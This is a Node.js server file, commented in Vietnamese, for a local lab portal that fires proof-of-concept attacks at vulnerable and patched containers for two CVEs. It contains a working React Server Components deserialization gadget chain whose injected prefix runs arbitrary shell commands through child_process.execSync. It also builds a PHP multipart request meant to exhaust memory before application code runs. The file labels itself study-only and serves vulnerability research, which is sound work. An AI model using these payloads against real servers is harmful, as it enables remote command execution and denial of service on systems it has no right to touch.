'use strict';
/**
 * portal/server.js — DVWA-style portal cho 2 CVE.
 *
 *   GET  /                              -> UI
 *   GET  /api/labs                      -> danh sach lab + trang thai
 *   GET  /api/labs/:id                  -> chi tiet
 *   POST /api/labs/:id/mode {mode}      -> vulnerable | patched
 *   POST /api/labs/:id/fire             -> chay PoC, tra verdict
 *
 * Portal chi goi HTTP toi 3 backend trong cung compose network:
 *   react2shell         : node + react-server-dom-webpack (doi ban bang npm)
 *   php2shell           : php:8.4.26-apache (dinh)
 *   php2shell-patched   : php:8.4.27-apache (da va)
 *
 * LOCAL STUDY ONLY.
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
const { URL } = require('url');

const PORT = parseInt(process.env.PORT || '8080', 10);
const REACT_URL = process.env.REACT_LAB_URL || 'http://react2shell:4001';
const PHP_VULN_URL = process.env.PHP_LAB_URL || 'http://php2shell:80';
const PHP_PATCHED_URL = process.env.PHP_PATCHED_URL || 'http://php2shell-patched:80';

const state = {
  react2shell: { mode: 'vulnerable', cached: null },
  php2shell: { mode: 'vulnerable', cached: null },
};

/* ------------------------------ helpers -------------------------------- */

function fetchText(url, { method = 'GET', body = null, headers = {}, timeout = 20000 } = {}) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const req = http.request(
      { hostname: u.hostname, port: u.port || 80, path: u.pathname + u.search, method, headers, timeout },
      (res) => {
        let data = '';
        res.on('data', (c) => (data += c));
        res.on('end', () => resolve({ status: res.statusCode, body: data }));
      }
    );
    req.on('timeout', () => { req.destroy(new Error(`timeout ${url}`)); });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

async function fetchJson(url, opts) {
  const r = await fetchText(url, opts);
  try { return { ...JSON.parse(r.body), _status: r.status }; }
  catch { return { _status: r.status, _raw: r.body.slice(0, 400) }; }
}

function readJsonBody(req) {
  return new Promise((resolve) => {
    let s = '';
    req.on('data', (c) => (s += c));
    req.on('end', () => { try { resolve(s ? JSON.parse(s) : {}); } catch { resolve({}); } });
  });
}

function sendJson(res, code, obj) {
  res.writeHead(code, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' });
  res.end(JSON.stringify(obj, null, 2));
}

/* --------------------------- PHP PoC (RCE precondition) ----------------- */

function phpTarget(mode) {
  return mode === 'patched' ? PHP_PATCHED_URL : PHP_VULN_URL;
}

function nestedName(base, depth) {
  let s = base;
  for (let i = 0; i < depth; i++) s += `[k${i}]`;
  return s;
}

function phpProbe(target, idx, o) {
  return new Promise((resolve) => {
    const u = new URL(target);
    const boundary = `----portal109618${idx}`;
    const t0 = Date.now();
    const req = http.request(
      {
        hostname: u.hostname,
        port: u.port || 80,
        path: '/',
        method: 'POST',
        headers: {
          'content-type': `multipart/form-data; boundary=${boundary}`,
          connection: 'close',
          'user-agent': 'cve-multi-lab/1.0',
        },
        timeout: 25000,
      },
      (res) => {
        let body = '';
        res.on('data', (c) => { if (body.length < 400) body += c; });
        res.on('end', () => resolve({ http: res.statusCode, ms: Date.now() - t0, body: body.trim() }));
      }
    );
    req.on('timeout', () => { req.destroy(); resolve({ http: 'TIMEOUT', ms: Date.now() - t0, body: '' }); });
    req.on('error', (e) => resolve({ http: 'ERR', ms: Date.now() - t0, body: e.code || e.message }));

    for (let p = 0; p < o.parts; p++) {
      req.write(`--${boundary}\r\nContent-Disposition: form-data; name="${nestedName('f' + p, o.nest)}"\r\n\r\nv\r\n`);
      req.write(`--${boundary}\r\nContent-Disposition: form-data; name="h${p}"\r\n`);
      let buf = '';
      for (let h = 0; h < o.headers; h++) {
        buf += `X-Pad-${h}: ${'a'.repeat(32)}\r\n`;
        if (buf.length > 65536) { req.write(buf); buf = ''; }
      }
      if (buf) req.write(buf);
      req.write('\r\nv\r\n');
      for (let e = 0; e < o.empties; e++) {
        req.write(
          `--${boundary}\r\nContent-Disposition: form-data; name="${nestedName('u' + p + '_' + e, o.nest)}"; ` +
          `filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n`
        );
      }
    }
    req.write(`--${boundary}--\r\n`);
    req.end();
  });
}

const PHP_POC = { headers: 200000, parts: 2, empties: 200, nest: 4, rounds: 2 };

/* ------------------------------- labs ---------------------------------- */

async function reactInfo() {
  const st = await fetchJson(`${REACT_URL}/status`, { timeout: 8000 });
  const version = st.react_server_dom_webpack || null;
  const known = typeof st.known_vulnerable === 'boolean' ? st.known_vulnerable : null;
  if (version) {
    state.react2shell.cached = { version, known };
    state.react2shell.mode = known ? 'vulnerable' : 'patched';
  }
  return {
    id: 'react2shell',
    name: 'React2Shell',
    cve: 'CVE-2025-55182',
    severity: '10.0 CRITICAL',
    kind: 'Deserialization (Flight) → RCE',
    mode: state.react2shell.mode,
    version: version || state.react2shell.cached?.version || '?',
    known_vulnerable: known,
    reachable: st._status === 200,
    note: 'Node + react-server-dom-webpack (không qua Next.js)',
  };
}

async function phpInfo() {
  const target = phpTarget(state.php2shell.mode);
  let r;
  try { r = await fetchText(target + '/', { timeout: 8000 }); }
  catch (e) { return { id: 'php2shell', reachable: false, error: e.message, mode: state.php2shell.mode }; }
  const m = /php=([0-9.]+)/.exec(r.body || '');
  const version = m ? m[1] : null;
  return {
    id: 'php2shell',
    name: 'PHP2Shell',
    cve: 'CVE-2026-109618',
    severity: '9.8 CRITICAL',
    kind: 'OOM + longjmp → invalid request state → RCE',
    mode: state.php2shell.mode,
    version: version || state.php2shell.cached?.version || '?',
    known_vulnerable: state.php2shell.mode === 'vulnerable',
    reachable: r.status === 200,
    note: 'Apache mod_php (đường đã được chứng minh)',
  };
}

// Chay lenh that trong process cua lab (RCE), tra stdout ve portal.
async function reactRceExec(cmd) {
  const boundary = '----portalexec' + Date.now();
  const safe = String(cmd || '').slice(0, 200);

  // _prefix: lay child_process qua process.mainModule (khong co require trong scope gadget)
  const prefix =
    '(function(){var cp=process.mainModule.require("child_process");' +
    'var o=cp.execSync(' + JSON.stringify(safe) + ',{encoding:"utf8",timeout:8000});' +
    'console.log("__PWN_BEGIN__\\n"+o+"__PWN_END__");})();//';

  const POC = {
    '0': '$1',
    '1': {
      status: 'resolved_model',
      reason: 0,
      _response: '$4',
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: '$2:then',
    },
    '2': '$@3',
    '3': [],
    '4': {
      _prefix: prefix,
      _formData: { get: '$3:constructor:constructor' },
      _chunks: '$2:_response:_chunks',
    },
  };

  let body = '';
  const parts = [];
  for (const k of Object.keys(POC)) {
    const v = JSON.stringify(POC[k]);
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`;
    parts.push({ name: k, value: v });
  }
  body += `--${boundary}--\r\n`;

  const headers = {
    'content-type': `multipart/form-data; boundary=${boundary}`,
    'user-agent': 'cve-multi-lab-portal/1.0',
  };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n` +
    `User-Agent: ${headers['user-agent']}\r\n\r\n` + body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 15000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 6000)),
  ]);
  const elapsed = Date.now() - t0;

  // Doi console server bat output (gadget lam promise khong resolve -> phai poll).
  let stats = null;
  const deadline = Date.now() + 6000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.some((l) => String(l).includes('__PWN_BEGIN__'))) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = ((stats && stats.console_log) || []).map(String);
  const joined = logs.join('\n');
  const m = /__PWN_BEGIN__\n?([\s\S]*?)\n?__PWN_END__/.exec(joined);
  const output = m ? m[1].trim() : null;

  const vulnerable = stats ? stats.known_vulnerable === true : null;
  const verdict = output ? 'VULNERABLE' : (vulnerable === false ? 'PATCHED' : 'NOT_TRIGGERED');

  return {
    verdict,
    headline: output
      ? 'RCE — lệnh đã chạy trong container'
      : verdict === 'PATCHED' ? 'Bản vá chặn payload' : 'Không nhận được output lệnh',
    summary: output
      ? `Gadget gọi child_process.execSync(${JSON.stringify(safe)}) ngay trong process Node của lab; output lấy từ console server. Chỉ trong container lab.`
      : verdict === 'PATCHED'
        ? '19.1.2 chặn prototype walk nên không tới được Function, lệnh không chạy.'
        : 'Payload treo hoặc lỗi; xem console server.',
    raw_request: rawRequest,
    command: safe,
    command_output: output,
    evidence: {
      '1. portal gui': `POST ${REACT_URL}/action (${Buffer.byteLength(body)} bytes, ${parts.length} field)`,
      '2. http client thay': resp.status === 'TIMEOUT_LOCAL'
        ? `khong co response sau ${elapsed}ms (gadget chiem thenable)`
        : `HTTP ${resp.status} sau ${elapsed}ms`,
      '3. lenh da chay': safe,
      '4. output (tu console server)': output === null ? '(khong co)' : output,
      '5. rsdw': stats ? `${stats.rsdw_version} (known_vulnerable=${stats.known_vulnerable})` : '(khong doc duoc /stats)',
    },
    request_fields: parts,
  };
}

async function fireReact(opts) {
  const mode = (opts && opts.mode) || 'marker';

  // RCE that: chay lenh trong container
  if (mode === 'exec') {
    return reactRceExec((opts && opts.cmd) || 'id; hostname; uname -a');
  }

  // Mode marker: payload goc (console.log 7*7+1), giu nguyen de doi chieu
  const boundary = '----portal55182' + Date.now();
  const POC = {
    '0': '$1',
    '1': {
      status: 'resolved_model',
      reason: 0,
      _response: '$4',
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: '$2:then',
    },
    '2': '$@3',
    '3': [],
    '4': {
      _prefix: 'console.log("RCE_MARKER_7x7+1=" + (7*7+1));//',
      _formData: { get: '$3:constructor:constructor' },
      _chunks: '$2:_response:_chunks',
    },
  };

  let body = '';
  const parts = [];
  for (const k of Object.keys(POC)) {
    const v = JSON.stringify(POC[k]);
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`;
    parts.push({ name: k, value: v });
  }
  body += `--${boundary}--\r\n`;

  const headers = {
    'content-type': `multipart/form-data; boundary=${boundary}`,
    'user-agent': 'cve-multi-lab-portal/1.0',
  };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n` +
    `User-Agent: ${headers['user-agent']}\r\n\r\n` +
    body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 9000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 4000)),
  ]);
  const elapsed = Date.now() - t0;

  let stats = null;
  const deadline = Date.now() + 4000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.some((l) => String(l).includes('RCE_MARKER_7x7+1=50'))) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = (stats && stats.console_log) || [];
  const rce = logs.some((l) => String(l).includes('RCE_MARKER_7x7+1=50'));
  const timedOut = resp.status === 'ERR' || resp.status === 'TIMEOUT' || resp.status === 'TIMEOUT_LOCAL';
  const entry = stats && stats.requests && stats.requests[0];
  const verdict = rce ? 'VULNERABLE' : (timedOut ? 'NOT_TRIGGERED' : 'PATCHED');

  return {
    verdict,
    headline: rce ? 'RCE TRIGGERED (qua HTTP)' : (timedOut ? 'Request treo' : 'Không trigger'),
    summary: rce
      ? 'Portal gui POST /action that qua HTTP; server goi await decodeReply nen thenable cua attacker duoc JS goi -> console.log chay va in marker.'
      : timedOut
        ? 'Request treo: gadget co the da chiem thenable. Kiem tra console_log.'
        : 'Payload chi decode thanh data (ban va 19.1.2).',
    raw_request: rawRequest,
    evidence: {
      '1. portal gui': `POST ${REACT_URL}/action (${Buffer.byteLength(body)} bytes, ${parts.length} field)`,
      '2. http client thay': timedOut ? `khong co response sau ${elapsed}ms (gadget chiem thenable)` : `HTTP ${resp.status} sau ${elapsed}ms`,
      '3. server ghi nhan': entry
        ? `path=${entry.path}, bytes=${entry.bytes}, fields=${entry.fields.map((f) => f.name).join(',')}`
        : '(chua co trong /stats)',
      '4. console server': logs.length ? JSON.stringify(logs.slice(-3)) : '[]',
      '5. body server tra ve': resp.body
        ? String(resp.body).slice(0, 200)
        : (resp.status === 'TIMEOUT_LOCAL' ? '(khong co response)' : '(rong)'),
      'rsdw_version': stats ? stats.rsdw_version : null,
      'known_vulnerable': stats ? stats.known_vulnerable : null,
    },
    request_fields: parts,
  };
}
async function firePhp(opts) {
  const target = phpTarget(state.php2shell.mode);
  const other = state.php2shell.mode === 'vulnerable' ? PHP_PATCHED_URL : PHP_VULN_URL;
  const boundary = '----portal109618' + Date.now();
  const o = PHP_POC;

  // Dung payload THAT: nhieu header + empty file control + ten field long nhau.
  const chunks = [];
  let bytes = 0;
  const push = (s) => { chunks.push(s); bytes += Buffer.byteLength(s); };

  for (let p = 0; p < o.parts; p++) {
    push(`--${boundary}\r\nContent-Disposition: form-data; name="f${p}[k0][k1][k2][k3]"\r\n\r\nv\r\n`);
    push(`--${boundary}\r\nContent-Disposition: form-data; name="h${p}"\r\n`);
    let buf = '';
    for (let h = 0; h < o.headers; h++) {
      buf += `X-Pad-${h}: ${'a'.repeat(32)}\r\n`;
      if (buf.length > 65536) { push(buf); buf = ''; }
    }
    if (buf) push(buf);
    push('\r\nv\r\n');
    for (let e = 0; e < o.empties; e++) {
      push(`--${boundary}\r\nContent-Disposition: form-data; name="u${p}_${e}[k]"; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n`);
    }
  }
  push(`--${boundary}--\r\n`);

  const body = chunks.join('');
  const head = body.slice(0, 900);
  const tail = body.slice(-200);
  const omitted = Math.max(0, bytes - head.length - tail.length);
  const rawRequest =
    `POST / HTTP/1.1\r\nHost: ${new URL(target).host}\r\n` +
    `Content-Type: multipart/form-data; boundary=${boundary}\r\n` +
    `Content-Length: ${bytes}\r\nUser-Agent: cve-multi-lab-portal/1.0\r\n\r\n` +
    head + (omitted > 0 ? `\r\n... [cat bot ${omitted} bytes] ...\r\n` : '') + tail;

  const t0 = Date.now();
  let resp;
  try {
    resp = await fetchText(target + '/', {
      method: 'POST',
      headers: { 'content-type': `multipart/form-data; boundary=${boundary}`, 'user-agent': 'cve-multi-lab-portal/1.0' },
      body,
      timeout: 45000,
    });
  } catch (e) {
    resp = { status: 'ERR', body: String(e.message) };
  }
  const ms = Date.now() - t0;

  let cross = null;
  try {
    const c = await phpProbe(other, 99, { ...PHP_POC, parts: 1, headers: 120000, empties: 60 });
    cross = { target: other, http: c.http };
  } catch { /* ignore */ }

  const s = resp.status;
  let verdict = 'NOT_TRIGGERED';
  if (s === 500) verdict = 'VULNERABLE';
  else if (s === 200) verdict = 'PATCHED';

  return {
    verdict,
    headline:
      verdict === 'VULNERABLE' ? 'OOM truoc application code'
        : verdict === 'PATCHED' ? 'Request xu ly binh thuong' : 'Khong ket luan',
    summary:
      verdict === 'VULNERABLE'
        ? 'Portal gui multipart that qua HTTP; PHP OOM trong luc parse body (php_request_startup), truoc khi index.php chay. Tren mod_php shutdown van chay tren state nua voi. Day la TIEN DE cua RCE, khong phai shell.'
        : verdict === 'PATCHED'
          ? 'Ban va xu ly body vuot post_max_size mot cach em; app chay binh thuong, khong OOM.'
          : 'Can tang cuong do payload hoac giam memory_limit.',
    raw_request: rawRequest,
    evidence: {
      '1. portal gui': `POST ${target}/ (${bytes} bytes, ${o.parts} part, ${o.headers} header/part, ${o.empties} empty file/part)`,
      '2. http client thay': s === 'ERR' ? `loi: ${resp.body}` : `HTTP ${s} sau ${ms}ms`,
      '3. y nghia': s === 500
        ? 'PHP Fatal error "Allowed memory size ... exhausted ... Unknown on line 0" => app chua chay'
        : s === 200 ? 'index.php chay binh thuong, khong OOM' : 'khong xac dinh',
      '4. cross-check': cross ? `${cross.target} -> HTTP ${cross.http}` : null,
      '5. body server tra ve': resp.body
        ? String(resp.body).slice(0, 200)
        : (s === 500 ? '(rong — display_errors=Off, loi nam trong Apache log)' : '(rong)'),
      'content_type': `multipart/form-data; boundary=${boundary}`,
      'content_length': String(bytes),
    },
    request_summary: {
      total_bytes: bytes,
      parts: o.parts,
      headers_per_part: o.headers,
      empty_file_controls_per_part: o.empties,
      nested_depth: o.nest,
    },
  };
}

const LABS = {
  react2shell: { info: reactInfo, fire: fireReact },
  php2shell: { info: phpInfo, fire: firePhp },
};

async function switchMode(id, mode) {
  if (id === 'react2shell') {
    const j = await fetchJson(`${REACT_URL}/swap?mode=${encodeURIComponent(mode)}`, { timeout: 180000 });
    if (j.ok === false || j._status >= 400) throw new Error(j.error || 'swap failed');
    state.react2shell.mode = mode;
    state.react2shell.cached = { version: j.rsdw_version, known: j.known_vulnerable };
    return { ok: true, mode, version: j.rsdw_version, known_vulnerable: j.known_vulnerable };
  }
  if (id === 'php2shell') {
    // Hai container cố định: đổi mode = đổi target.
    state.php2shell.mode = mode;
    const info = await phpInfo();
    return { ok: info.reachable === true, mode, version: info.version };
  }
  throw new Error('unknown lab');
}

/* ------------------------------- HTTP ---------------------------------- */

const INDEX = fs.readFileSync(path.join(__dirname, 'public', 'index.html'), 'utf8');

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  const p = url.pathname;

  try {
    if (req.method === 'GET' && (p === '/' || p === '/index.html')) {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(INDEX);
      return;
    }

    if (req.method === 'GET' && p === '/api/labs') {
      const [a, b] = await Promise.all([reactInfo(), phpInfo()]);
      sendJson(res, 200, { labs: [a, b] });
      return;
    }

    const m = /^\/api\/labs\/([a-z0-9-]+)(?:\/(mode|fire))?$/.exec(p);
    if (m) {
      const id = m[1];
      const action = m[2];
      if (!LABS[id]) { sendJson(res, 404, { error: 'unknown lab' }); return; }

      if (req.method === 'GET' && !action) {
        sendJson(res, 200, await LABS[id].info());
        return;
      }
      if (req.method === 'POST' && action === 'mode') {
        const body = await readJsonBody(req);
        const mode = body.mode;
        if (mode !== 'vulnerable' && mode !== 'patched') {
          sendJson(res, 400, { error: 'mode must be vulnerable|patched' });
          return;
        }
        const r = await switchMode(id, mode);
        sendJson(res, 200, r);
        return;
      }
      if (req.method === 'POST' && action === 'fire') {
        const body = await readJsonBody(req);
        const r = await LABS[id].fire({
          mode: body.mode || 'marker',
          cmd: body.cmd || null,
        });
        sendJson(res, 200, { lab: id, mode: state[id].mode, ...r });
        return;
      }
    }

    sendJson(res, 404, { error: 'not found' });
  } catch (e) {
    sendJson(res, 500, { error: e.message });
  }
});

server.listen(PORT, () => {
  console.log(`[portal] http://localhost:${PORT}`);
  console.log(`[portal] react=${REACT_URL} php=${PHP_VULN_URL} / ${PHP_PATCHED_URL}`);
  console.log('[portal] LOCAL STUDY ONLY — vulnerable on purpose');
});
